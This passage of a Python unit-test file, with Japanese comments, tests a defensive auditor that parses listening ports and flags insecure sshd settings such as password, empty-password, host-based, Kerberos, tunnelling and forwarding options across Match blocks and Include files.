import datetime
import io
import json
import os
import pathlib
import stat
import tempfile
import unittest
import zipfile
from unittest import mock

from rusuban import ledger, orina_cli, orina_patrol


class ParseTest(unittest.TestCase):
    def test_listening_and_loopback(self):
        text = ("State Recv-Q Send-Q Local Address:Port Peer\n"
                "LISTEN 0 4096 127.0.0.1:8642 0.0.0.0:*\n"
                "LISTEN 0 4096 0.0.0.0:22 0.0.0.0:*\n")
        addrs = orina_patrol.parse_listening(text)
        self.assertEqual(addrs, ["127.0.0.1:8642", "0.0.0.0:22"])
        self.assertTrue(orina_patrol.is_loopback("127.0.0.1:8642"))
        self.assertFalse(orina_patrol.is_loopback("0.0.0.0:22"))

    def test_password_auth_parse(self):
        self.assertIsNone(
            orina_patrol.parse_sshd_password_auth("# comment\n"))
        self.assertEqual(
            orina_patrol.parse_sshd_password_auth(
                "PasswordAuthentication no\n"), "no")
        # sshd は最初に得た値を使い、後続の同じ設定は無視する。
        # 最後の値を読むと yes→no の有効設定を見逃す
        self.assertEqual(
            orina_patrol.parse_sshd_password_auth(
                "PasswordAuthentication yes\n"
                "PasswordAuthentication no\n"), "yes")
        self.assertEqual(
            orina_patrol.parse_sshd_password_auth(
                "PasswordAuthentication no\n"
                "PasswordAuthentication yes\n"), "no")
        # 区切りは = でもよい
        self.assertEqual(
            orina_patrol.parse_sshd_password_auth(
                "PasswordAuthentication=no\n"), "no")
        # Match 配下は条件付きで全体設定ではない
        self.assertIsNone(
            orina_patrol.parse_sshd_password_auth(
                "Match User alice\n"
                "  PasswordAuthentication no\n"))

    def test_local_sshd_follows_include_in_order(self):
        # Include 先で先に yes が設定されていれば、本体末尾の
        # no は効かずパスワード認証は有効なまま
        files = {
            "/etc/ssh/sshd_config":
                "Include /etc/ssh/sshd_config.d/*.conf\n"
                "PasswordAuthentication no\n",
            "/etc/ssh/sshd_config.d/50-cloud.conf":
                "PasswordAuthentication yes\n",
        }
        findings = orina_patrol.check_local_sshd(
            config_paths=("/etc/ssh/sshd_config",),
            read=files.get,
            glob_fn=lambda pattern: [
                "/etc/ssh/sshd_config.d/50-cloud.conf"])
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        # Include 先で no なら本体に設定が無くても無効化済み
        files["/etc/ssh/sshd_config.d/50-cloud.conf"] = \
            "PasswordAuthentication no\n"
        files["/etc/ssh/sshd_config"] = \
            "Include /etc/ssh/sshd_config.d/*.conf\n"
        self.assertEqual(orina_patrol.check_local_sshd(
            config_paths=("/etc/ssh/sshd_config",),
            read=files.get,
            glob_fn=lambda pattern: [
                "/etc/ssh/sshd_config.d/50-cloud.conf"]), [])

    @unittest.skipUnless(hasattr(os, "mkfifo"), "mkfifo が無い")
    def test_local_sshd_fifo_config_does_not_hang(self):
        # 設定先が FIFO へ差し替わっていると素の open は
        # 書き手待ちで止まり巡回が戻らない。止まらずに
        # 「確認できない」所見へ落ちること。通常ファイルと
        # 不存在は従来どおり読める・素通りすること
        with tempfile.TemporaryDirectory() as tmp:
            fifo = os.path.join(tmp, "sshd_config")
            os.mkfifo(fifo)
            findings = orina_patrol.check_local_sshd(
                config_paths=(fifo,),
                glob_fn=lambda pattern: [])
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-UNKNOWN"])
            normal = os.path.join(tmp, "sshd_config.normal")
            with open(normal, "w", encoding="utf-8") as handle:
                handle.write("PasswordAuthentication no\n")
            self.assertEqual(orina_patrol.check_local_sshd(
                config_paths=(normal,),
                glob_fn=lambda pattern: []), [])
            self.assertEqual(orina_patrol.check_local_sshd(
                config_paths=(os.path.join(tmp, "missing"),),
                glob_fn=lambda pattern: []), [])

    def test_local_sshd_pam_keyboard_interactive(self):
        # PasswordAuthentication no でも UsePAM yes なら
        # keyboard-interactive 経由でパスワード認証が残る
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\nUsePAM yes\n"
                "KbdInteractiveAuthentication yes\n",
                # keyboard-interactive の既定は有効
                "PasswordAuthentication no\nUsePAM yes\n",
                # 旧名も同じ設定
                "PasswordAuthentication no\nUsePAM yes\n"
                "ChallengeResponseAuthentication yes\n",
                # Match 配下の no は全体設定ではない
                "PasswordAuthentication no\nUsePAM yes\n"
                "Match User alice\n"
                "  KbdInteractiveAuthentication no\n"):
            self.assertEqual([f.rule_id for f in check(config)],
                             ["R-ORINA-SSH-PASSWORD"], config)
        for config in (
                "PasswordAuthentication no\nUsePAM yes\n"
                "KbdInteractiveAuthentication no\n",
                # UsePAM が有効でなければこの経路は無い
                "PasswordAuthentication no\nUsePAM no\n"
                "KbdInteractiveAuthentication yes\n",
                "PasswordAuthentication no\n"
                "KbdInteractiveAuthentication yes\n"):
            self.assertEqual(check(config), [], config)

    def test_sshd_permit_empty_passwords(self):
        # パスワード認証を無効化しても PermitEmptyPasswords が
        # 有効なら、空パスワードのアカウントが資格情報なし
        # (none) で成功しうるため沈黙しない
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "KbdInteractiveAuthentication no\n"
                "PermitEmptyPasswords yes\n",
                # Match 配下の yes は条件に合う接続で上書きする
                "PasswordAuthentication no\n"
                "PermitEmptyPasswords no\n"
                "Match User alice\n"
                "  PermitEmptyPasswords yes\n",
                # 鍵必須に絞られていても空パスワード許可は残る
                "PasswordAuthentication yes\n"
                "AuthenticationMethods publickey\n"
                "PermitEmptyPasswords yes\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("PermitEmptyPasswords",
                          findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n"
                "PermitEmptyPasswords no\n",
                # 最初の no が使われ後続 yes は効かない
                "PasswordAuthentication no\n"
                "PermitEmptyPasswords no\n"
                "PermitEmptyPasswords yes\n",
                # 同じ Match ブロック内では最初の no が使われる
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  PermitEmptyPasswords no\n"
                "  PermitEmptyPasswords yes\n"):
            self.assertEqual(check(config), [], config)
        # Windows機側も同じ判定で、取得コマンドが設定行を拾う
        self.assertIn("PermitEmptyPasswords",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "PermitEmptyPasswords yes\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "PermitEmptyPasswords no\n", "windows"), [])

    def test_sshd_hostbased_authentication(self):
        # パスワード認証を無効化しても HostbasedAuthentication
        # が有効なら、接続元ホストの信頼だけで成功しうるため
        # 沈黙しない (既定は no)
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "KbdInteractiveAuthentication no\n"
                "HostbasedAuthentication yes\n",
                # Match 配下の yes は条件に合う接続で上書きする
                "PasswordAuthentication no\n"
                "HostbasedAuthentication no\n"
                "Match User alice\n"
                "  HostbasedAuthentication yes\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("HostbasedAuthentication",
                          findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n"
                "HostbasedAuthentication no\n",
                # 最初の no が使われ後続 yes は効かない
                "PasswordAuthentication no\n"
                "HostbasedAuthentication no\n"
                "HostbasedAuthentication yes\n",
                # 同じ Match ブロック内では最初の no が使われる
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  HostbasedAuthentication no\n"
                "  HostbasedAuthentication yes\n"):
            self.assertEqual(check(config), [], config)
        # Windows機側も同じ判定で、取得コマンドが設定行を拾う
        self.assertIn("HostbasedAuthentication",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "HostbasedAuthentication yes\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("HostbasedAuthentication",
                      findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "HostbasedAuthentication no\n", "windows"), [])

    def test_sshd_strictmodes_no(self):
        # パスワード認証を無効化しても StrictModes が無効なら、
        # authorized_keys が書き換え可能でも鍵認証が通るため
        # 沈黙しない (既定は yes)
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "KbdInteractiveAuthentication no\n"
                "StrictModes no\n",
                # Match 配下の no は条件に合う接続で上書きする
                "PasswordAuthentication no\n"
                "StrictModes yes\n"
                "Match User alice\n"
                "  StrictModes no\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("StrictModes", findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n"
                "StrictModes yes\n",
                # 最初の yes が使われ後続 no は効かない
                "PasswordAuthentication no\n"
                "StrictModes yes\n"
                "StrictModes no\n",
                # 同じ Match ブロック内では最初の yes が使われる
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  StrictModes yes\n"
                "  StrictModes no\n"):
            self.assertEqual(check(config), [], config)
        # Windows機側も同じ判定で、取得コマンドが設定行を拾う
        self.assertIn("StrictModes",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "StrictModes no\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("StrictModes", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "StrictModes yes\n", "windows"), [])

    def test_sshd_permitrootlogin_yes(self):
        # PermitRootLogin yes は root 直接ログインの入口で、
        # パスワード認証を無効化しても単独で沈黙しない
        # (既定 prohibit-password・forced-commands-only・no
        # では沈黙)
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "KbdInteractiveAuthentication no\n"
                "PermitRootLogin yes\n",
                # Match 配下の yes は条件に合う接続で上書きする
                "PasswordAuthentication no\n"
                "PermitRootLogin prohibit-password\n"
                "Match User alice\n"
                "  PermitRootLogin yes\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("PermitRootLogin", findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n"
                "PermitRootLogin prohibit-password\n",
                "PasswordAuthentication no\n"
                "PermitRootLogin forced-commands-only\n",
                "PasswordAuthentication no\n"
                "PermitRootLogin no\n",
                # 最初の prohibit-password が使われ後続 yes は効かない
                "PasswordAuthentication no\n"
                "PermitRootLogin prohibit-password\n"
                "PermitRootLogin yes\n",
                # 同じ Match ブロック内では最初の値が使われる
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  PermitRootLogin no\n"
                "  PermitRootLogin yes\n"):
            self.assertEqual(check(config), [], config)
        # Windows機側も同じ判定で、取得コマンドが設定行を拾う
        self.assertIn("PermitRootLogin",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "PermitRootLogin yes\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("PermitRootLogin", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "PermitRootLogin prohibit-password\n", "windows"), [])

    def test_sshd_gatewayports_open(self):
        # GatewayPorts yes/clientspecified はリモート転送の
        # 待ち受けを外部へ開けられるため、パスワード認証が
        # 無効でも単独で沈黙しない (既定 no では沈黙)
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "GatewayPorts yes\n",
                "PasswordAuthentication no\n"
                "GatewayPorts clientspecified\n",
                "PasswordAuthentication no\n"
                "GatewayPorts no\n"
                "Match User alice\n"
                "  GatewayPorts yes\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("GatewayPorts", findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n"
                "GatewayPorts no\n",
                # 最初の no が使われ後続 yes は効かない
                "PasswordAuthentication no\n"
                "GatewayPorts no\n"
                "GatewayPorts yes\n",
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  GatewayPorts no\n"
                "  GatewayPorts yes\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("GatewayPorts",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "GatewayPorts clientspecified\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("GatewayPorts", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "GatewayPorts no\n", "windows"), [])

    def test_sshd_permittunnel_open(self):
        # PermitTunnel yes/ethernet/point-to-point は tun/tap
        # で内部ネットワークへ到達できるため、パスワード認証
        # が無効でも単独で沈黙しない (既定 no では沈黙)
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "PermitTunnel yes\n",
                "PasswordAuthentication no\n"
                "PermitTunnel ethernet\n",
                "PasswordAuthentication no\n"
                "PermitTunnel point-to-point\n",
                "PasswordAuthentication no\n"
                "PermitTunnel no\n"
                "Match User alice\n"
                "  PermitTunnel yes\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("PermitTunnel", findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n"
                "PermitTunnel no\n",
                # 最初の no が使われ後続 yes は効かない
                "PasswordAuthentication no\n"
                "PermitTunnel no\n"
                "PermitTunnel yes\n",
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  PermitTunnel no\n"
                "  PermitTunnel yes\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("PermitTunnel",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "PermitTunnel ethernet\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("PermitTunnel", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "PermitTunnel no\n", "windows"), [])

    def test_sshd_permituserenvironment_open(self):
        # PermitUserEnvironment yes・変数名パターンは環境変数
        # の差し込みでログイン時の実行へ影響しうるため、
        # パスワード認証が無効でも単独で沈黙しない (既定 no)
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "PermitUserEnvironment yes\n",
                "PasswordAuthentication no\n"
                "PermitUserEnvironment LD_*\n",
                "PasswordAuthentication no\n"
                "PermitUserEnvironment no\n"
                "Match User alice\n"
                "  PermitUserEnvironment yes\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("PermitUserEnvironment",
                          findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n"
                "PermitUserEnvironment no\n",
                # 最初の no が使われ後続 yes は効かない
                "PasswordAuthentication no\n"
                "PermitUserEnvironment no\n"
                "PermitUserEnvironment yes\n",
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  PermitUserEnvironment no\n"
                "  PermitUserEnvironment yes\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("PermitUserEnvironment",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "PermitUserEnvironment yes\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("PermitUserEnvironment", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "PermitUserEnvironment no\n", "windows"), [])

    def test_sshd_weak_pubkey_algorithms(self):
        # PubkeyAcceptedAlgorithms で ssh-rsa (SHA-1署名)・
        # ssh-dss を有効化すると、パスワード認証が無効でも
        # 弱い署名で鍵認証が通りうるため単独で沈黙しない
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "PubkeyAcceptedAlgorithms +ssh-rsa\n",
                "PasswordAuthentication no\n"
                "PubkeyAcceptedAlgorithms ssh-ed25519,ssh-dss\n",
                "PasswordAuthentication no\n"
                "PubkeyAcceptedKeyTypes ^ssh-rsa\n",
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  PubkeyAcceptedAlgorithms +ssh-rsa\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("PubkeyAcceptedAlgorithms",
                          findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                # rsa-sha2-* は SHA-2 で対象外
                "PasswordAuthentication no\n"
                "PubkeyAcceptedAlgorithms "
                "rsa-sha2-256,rsa-sha2-512\n",
                # - は除外指定で有効化ではない
                "PasswordAuthentication no\n"
                "PubkeyAcceptedAlgorithms -ssh-rsa,ssh-dss\n",
                # 最初の値が使われ後続の弱い指定は効かない
                "PasswordAuthentication no\n"
                "PubkeyAcceptedAlgorithms ssh-ed25519\n"
                "PubkeyAcceptedAlgorithms +ssh-rsa\n",
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  PubkeyAcceptedAlgorithms ssh-ed25519\n"
                "  PubkeyAcceptedAlgorithms +ssh-rsa\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("PubkeyAcceptedAlgorithms",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "PubkeyAcceptedAlgorithms +ssh-rsa\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("PubkeyAcceptedAlgorithms",
                      findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "PubkeyAcceptedAlgorithms rsa-sha2-512\n",
            "windows"), [])

    def test_sshd_x11forwarding_open(self):
        # X11Forwarding yes は接続先から手元のXサーバーへ
        # 到達できキー入力の盗聴等につながりうるため、
        # パスワード認証が無効でも単独で沈黙しない (既定 no)
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "X11Forwarding yes\n",
                "PasswordAuthentication no\n"
                "X11Forwarding no\n"
                "Match User alice\n"
                "  X11Forwarding yes\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  X11Forwarding yes\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("X11Forwarding", findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n"
                "X11Forwarding no\n",
                # 最初の no が使われ後続 yes は効かない
                "PasswordAuthentication no\n"
                "X11Forwarding no\n"
                "X11Forwarding yes\n",
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  X11Forwarding no\n"
                "  X11Forwarding yes\n",
                # Match all の no が後続の条件付き yes を止める
                "PasswordAuthentication no\n"
                "Match all\n"
                "  X11Forwarding no\n"
                "Match User alice\n"
                "  X11Forwarding yes\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("X11Forwarding",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "X11Forwarding yes\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("X11Forwarding", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "X11Forwarding no\n", "windows"), [])

    def test_sshd_gssapi_open(self):
        # GSSAPIAuthentication yes は Kerberos チケットを持つ
        # 接続元が鍵・パスワードなしで成功しうるため、
        # パスワード認証が無効でも単独で沈黙しない (既定 no)
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "GSSAPIAuthentication yes\n",
                "PasswordAuthentication no\n"
                "GSSAPIAuthentication no\n"
                "Match User alice\n"
                "  GSSAPIAuthentication yes\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  GSSAPIAuthentication yes\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("GSSAPIAuthentication",
                          findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n"
                "GSSAPIAuthentication no\n",
                # 最初の no が使われ後続 yes は効かない
                "PasswordAuthentication no\n"
                "GSSAPIAuthentication no\n"
                "GSSAPIAuthentication yes\n",
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  GSSAPIAuthentication no\n"
                "  GSSAPIAuthentication yes\n",
                # Match all の no が後続の条件付き yes を止める
                "PasswordAuthentication no\n"
                "Match all\n"
                "  GSSAPIAuthentication no\n"
                "Match User alice\n"
                "  GSSAPIAuthentication yes\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("GSSAPIAuthentication",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "GSSAPIAuthentication yes\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("GSSAPIAuthentication",
                      findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "GSSAPIAuthentication no\n", "windows"), [])

    def test_sshd_gssapikeyexchange_open(self):
        # GSSAPIKeyExchange yes は鍵交換の段階で GSSAPI 認証が
        # 通り、GSSAPIAuthentication を no にしても Kerberos
        # チケットを持つ接続元が鍵・パスワードなしで成功しうる
        # ため単独で沈黙しない (既定 no、Match 配下では使えない
        # 指令のため全体設定だけを見る)
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "GSSAPIKeyExchange yes\n",
                "PasswordAuthentication no\n"
                "GSSAPIAuthentication no\n"
                "GSSAPIKeyExchange yes\n",
                "PasswordAuthentication no\n"
                "GSSAPIKeyExchange=yes\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("GSSAPIKeyExchange",
                          findings[0].summary)
        for config in (
                "PasswordAuthentication no\n"
                "GSSAPIKeyExchange no\n",
                # 最初の no が使われ後続 yes は効かない
                "PasswordAuthentication no\n"
                "GSSAPIKeyExchange no\n"
                "GSSAPIKeyExchange yes\n",
                # Match 配下では使えない指令のため沈黙する
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  GSSAPIKeyExchange yes\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("GSSAPIKeyExchange",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "GSSAPIKeyExchange yes\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("GSSAPIKeyExchange",
                      findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "Match User alice\n"
            "  GSSAPIKeyExchange yes\n", "windows"), [])

    def test_sshd_kerberos_open(self):
        # KerberosAuthentication yes は Kerberos の資格情報を
        # 持つ接続元が鍵・ローカルパスワードなしで成功しうる
        # ため、パスワード認証が無効でも単独で沈黙しない
        # (既定 no)
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "KerberosAuthentication yes\n",
                "PasswordAuthentication no\n"
                "KerberosAuthentication no\n"
                "Match User alice\n"
                "  KerberosAuthentication yes\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  KerberosAuthentication yes\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("KerberosAuthentication",
                          findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n"
                "KerberosAuthentication no\n",
                # 最初の no が使われ後続 yes は効かない
                "PasswordAuthentication no\n"
                "KerberosAuthentication no\n"
                "KerberosAuthentication yes\n",
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  KerberosAuthentication no\n"
                "  KerberosAuthentication yes\n",
                # Match all の no が後続の条件付き yes を止める
                "PasswordAuthentication no\n"
                "Match all\n"
                "  KerberosAuthentication no\n"
                "Match User alice\n"
                "  KerberosAuthentication yes\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("KerberosAuthentication",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "KerberosAuthentication yes\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("KerberosAuthentication",
                      findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "KerberosAuthentication no\n", "windows"), [])

    def test_sshd_logingrace_zero(self):
        # LoginGraceTime 0 は認証が終わらない接続を無期限に
        # 保持でき、未認証接続の積み上げで正規接続を締め出す
        # 足場になるため、パスワード認証が無効でも単独で
        # 沈黙しない (既定 120 秒)
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "LoginGraceTime 0\n",
                "PasswordAuthentication no\n"
                "LoginGraceTime 120\n"
                "Match User alice\n"
                "  LoginGraceTime 0\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  LoginGraceTime 0s\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("LoginGraceTime",
                          findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n"
                "LoginGraceTime 120\n",
                # 最初の有限値が使われ後続 0 は効かない
                "PasswordAuthentication no\n"
                "LoginGraceTime 60\n"
                "LoginGraceTime 0\n",
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  LoginGraceTime 60\n"
                "  LoginGraceTime 0\n",
                # Match all の有限値が後続の条件付き 0 を止める
                "PasswordAuthentication no\n"
                "Match all\n"
                "  LoginGraceTime 60\n"
                "Match User alice\n"
                "  LoginGraceTime 0\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("LoginGraceTime",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "LoginGraceTime 0\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("LoginGraceTime",
                      findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "LoginGraceTime 120\n", "windows"), [])

    def test_sshd_allowtcpforwarding_open(self):
        # AllowTcpForwarding 有効だと SSH で入った利用者が
        # ポート転送で内部向けサービスへ到達したり内部
        # サービスを外部へさらしたりできるため、パスワード
        # 認証が無効でも単独で沈黙しない。既定は yes だが
        # 明示された有効値だけを拾う
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "AllowTcpForwarding yes\n",
                "PasswordAuthentication no\n"
                "AllowTcpForwarding local\n",
                "PasswordAuthentication no\n"
